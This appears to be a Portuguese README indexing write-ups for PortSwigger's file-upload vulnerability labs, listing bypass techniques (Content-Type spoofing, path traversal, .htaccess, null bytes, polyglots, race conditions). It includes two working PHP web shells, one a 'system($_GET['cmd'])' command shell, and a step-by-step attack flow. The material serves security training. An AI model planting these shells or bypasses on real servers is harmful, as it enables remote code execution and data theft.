# File Upload Vulnerabilities — PortSwigger Labs

Vulnerabilidades de upload de arquivo ocorrem quando o servidor permite upload de arquivos sem validar adequadamente extensão, tipo MIME, conteúdo ou tamanho. O impacto vai de XSS até RCE completo.

## Índice de Labs

| # | Lab | Nível | Técnica Principal |
|---|-----|-------|-------------------|
| 01 | [Remote Code Execution via Web Shell Upload](lab-01-rce-web-shell-upload.md) | Apprentice | Upload direto de `.php` sem validação |
| 02 | [Web Shell Upload via Content-Type Restriction Bypass](lab-02-content-type-bypass.md) | Apprentice | Modificar `Content-Type` para `image/jpeg` |
| 03 | [Web Shell Upload via Path Traversal](lab-03-path-traversal.md) | Practitioner | `..%2f` no `filename` para escapar do diretório |
| 04 | [Web Shell Upload via Extension Blacklist Bypass](lab-04-extension-blacklist-bypass.md) | Practitioner | Upload de `.htaccess` + extensão customizada |
| 05 | [Web Shell Upload via Obfuscated File Extension](lab-05-obfuscated-extension.md) | Practitioner | Null byte `%00` para truncar extensão |
| 06 | [Remote Code Execution via Polyglot Web Shell Upload](lab-06-polyglot-web-shell.md) | Expert | Arquivo polyglot JPEG+PHP com ExifTool |
| 07 | [Web Shell Upload via Race Condition](lab-07-race-condition.md) | Expert | Race condition entre salvar e validar |

## Web Shell PHP de Referência

Leitura de arquivo:
```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Shell interativo:
```php
<?php system($_GET['cmd']); ?>
```

## Fluxo de Ataque Típico

1. Identificar o endpoint de upload (avatar, imagem de perfil, documento)
2. Tentar fazer upload de um arquivo `.php` com conteúdo malicioso
3. Descobrir onde o arquivo é armazenado (ex.: `/files/avatars/`)
4. Acessar o arquivo via browser/curl para executar o código
